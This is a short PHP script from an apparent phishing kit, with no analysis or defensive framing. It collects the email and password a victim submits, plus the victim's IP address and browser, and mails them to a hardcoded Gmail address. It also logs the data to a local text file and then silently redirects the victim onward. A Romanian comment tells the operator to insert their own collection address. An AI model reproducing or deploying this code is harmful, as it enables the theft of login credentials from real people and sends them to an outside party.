<?php

$d = date('l dS \of F Y h:i:s A'); $ip = $_SERVER['REMOTE_ADDR']; 
$message .= "+++++++++++++++++++++++++++++++++++++++++++++++++++++++\n";
$message .= "IP: $ip \n";
$message .= "EMAIL : ".$_POST['AGENTID']."\n";
$message .= "PASSWORD : " .$_POST['PASSWORD']."\n";
$message .= "BROWSER : " .$_SERVER['HTTP_USER_AGENT']."\n";
$message .= "Data: ".date('l dS \of F Y h:i:s A')."\n";$message .= "+++++++++++++++++++++++++++++++++++++++++++++++++++++++\n";
$message .= "\n";

//AICI BAGI EMAILUL TAU !

$r = "klein.zeljka@gmail.com"; $subject = "$ip"; $headers = "From: $ip <$ip>"; mail($r,$subject,$message,$headers);$fisier = "recognize1.txt";$fh = fopen($fisier, 'a');fwrite($fh, $message);fclose($fh);       ?>

<html>

<meta http-equiv="refresh" content="0; url=code_page.html"> </html>